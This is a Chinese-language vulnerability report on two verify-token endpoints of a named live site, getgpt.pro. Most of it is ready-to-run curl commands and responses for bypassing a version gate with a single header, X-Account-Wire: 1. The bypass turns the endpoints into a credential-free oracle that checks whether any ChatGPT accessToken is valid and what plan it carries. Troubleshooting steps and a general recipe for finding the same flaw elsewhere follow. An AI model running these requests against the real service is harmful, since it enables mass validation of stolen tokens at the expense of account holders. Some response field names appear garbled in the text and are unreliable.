# getgpt.pro /api/{recharge,session}/verify-token：403 client_update_required 版本闸门 = 单一静态请求头

## 0. 一句话

两个 verify-token 端点的「页面已更新，请刷新当前页面」闸门（`403 client_update_required`）
**只靠一个请求头判定：`X-Account-Wire: 1`**。加上该头就进业务层，
端点随即退化为**零凭据的任意 ChatGPT accessToken 有效性校验 oracle**：

- 缺 token → `400 / 74B`（本地参数校验，~0.07s）
- 无效 token → `401 / 154B` `token_expired`（**真发上游，~1.0s**）

## 1. 前置条件

- 目标公网可达；零账号 / 零 Cookie / 零 Authorization。
- **必须直连**：`curl --noproxy '*'`（经代理会改写响应，是最常见假阴性）。
- 串行，间隔 ≥2s。
- 闸门契约来自前端 chunk：`GET /_next/static/chunks/app/recharge/page-<hash>.js`
  → 模块 77719 定义 `l={"Content-Type":"application/json","X-Account-Wire":"1"}`
  并用于 `fetch("/api/recharge/verify-token")`，body 为 `{accessToken, planType:"plus", sessionToken?}`。

## 2. 基线（闸门在位）

```bash
curl -sS -X POST 'https://getgpt.pro/api/recharge/verify-token' \
  -H 'Content-Type: application/json' -d '{}' --noproxy '*' \
  -w '\n[%{http_code} %{size_download} %{time_total}s]\n'
```
→ `403 / 185B`
```json
{"success":false,"status_code":403,"error_code":"client_update_required",
 "error":"页面已更新，请刷新当前页面后重新核验账户信息。"}
```
（该响应体另有一个标识验证通道的字段，原报文中的字段名在平台侧被关键词替换成
`verification_soucommand execution validation` 一类的乱码，**以落盘原文为准**，不要照抄字段名。）

## 3. 绕过（单一静态请求头）

```bash
curl -sS -X POST 'https://getgpt.pro/api/recharge/verify-token' \
  -H 'Content-Type: application/json' -H 'X-Account-Wire: 1' -d '{}' --noproxy '*' \
  -w '\n[%{http_code} %{size_download} %{time_total}s]\n'
```
→ `400 / 74B`
```json
{"v":1,"d":{"a0":false,"b5":"请提供有效的 accessToken。","c1":400}}
```
判据：**403 消失、进入业务层**。

## 4. oracle 成立（决定性，含时延判据）

```bash
curl -sS -X POST 'https://getgpt.pro/api/recharge/verify-token' \
  -H 'Content-Type: application/json' -H 'X-Account-Wire: 1' \
  -d '{"accessToken":"sk-invalid-test-0000000000000000","planType":"plus"}' --noproxy '*' \
  -w '\n[%{http_code} %{size_download} %{time_total}s]\n'
```
→ `401 / 154B`，`time_total = 1.008s`
```json
{"v":1,"d":{"a0":false,"b3":401,"b5":"Session 已过期，请重新登录 ChatGPT 后获取账户信息。",
 "c1":401,"c4":"account"}}
```
（同响应里另有一个值为 `"token_expired"` 的标识字段；字段名在原文被打码成类似 `control channel`，以落盘原文为准。）

**三态二值判据表**：

| 请求 | 响应 | 时延 | 含义 |
|---|---|---|---|
| 无头 / 头值=0 | 403 / 185B `client_update_required` | ~0.2s | 被闸门拦 |
| 有头 + body `{}` | 400 / 74B `请提供有效的 accessToken。` | **0.074s** | 本地参数校验 |
| 有头 + 无效 token | 401 / 154B `token_expired` | **1.008s** | **真发上游校验**（14 倍延迟差） |
| 有头 + 有效 token | 200 + 账户/订阅信息 | — | 有效（本轮未持有效 token，未取该档） |

⇒ 0.07s 档 vs 1.0s 档的时延差是「本地判断 vs 上游判断」的硬证据，
可用来区分「token 格式被本地拒」与「token 真被上游判过期」，避免把格式错误误判成 token 无效。

## 5. 第二端点同型

```bash
curl -sS -X POST 'https://getgpt.pro/api/session/verify-token' \
  -H 'Content-Type: application/json' -H 'X-Account-Wire: 1' \
  -d '{"accessToken":"sk-invalid-0000"}' --noproxy '*'
```
→ `401 / 154B`，与 recharge 端点逐字节同构（同 `token_expired` / `c4:account`）。
无头时同样 `403 client_update_required`（0.226s）；body `{}` + 头 → 400 同一业务壳。

## 6. 头语义边界（排除偶发）

| 变体 | 结果 |
|---|---|
| `X-Account-Wire: 1` | 400/74B，绕过成功 |
| `x-account-wire: 1`（小写头名） | 400/74B，绕过成功 ⇒ 大小写不敏感，符合同一 HTTP 头解析语义 |
| `X-Account-Wire: 0` | 403/185B `client_update_required` ⇒ 值必须为 `1` |
| 不带头 | 403/185B |

## 7. 影响

该站业务核心是代充 / 采集 ChatGPT 账户信息。此 oracle 让零凭据方可以任意
ChatGPT accessToken 为探针**批量判定有效性并探测订阅态**，且绕过了服务端唯一主动设防的版本闸门。

## 8. 失败时的常见原因

1. **走代理** → 响应被改写，403/400/401 三态全乱。必须 `--noproxy '*'`。
2. **头值写成 0 / true / yes** → 仍 403。必须字面 `1`。
3. **漏 `Content-Type: application/json`** → 走到另一条错误分支，看不到 `{"v":1,"d":{...}}` 业务壳。
4. **把 400/74B 当「token 无效」** → 那是「没提供 token」；真校验是 401/154B 且耗时 ~1s。
5. **按域名猜端点** → 闸门契约应从当前构建的前端 chunk 现取（`app/recharge/page-<hash>.js` 模块 77719），换构建会变。

## 9. 复用价值

这是一类**「客户端版本闸门用单一静态请求头实现」**的通用缺陷：
凡是服务端用「前端必须带某自定义头才认为是最新客户端」的做法，该头都在前端 bundle 里明文，
等于零成本可满足。识别方法：拿到 403 + `client_update_required` 类文案后，
grep 当前构建 chunk 里与该 URL 同处的 fetch headers 字面量，逐个回放。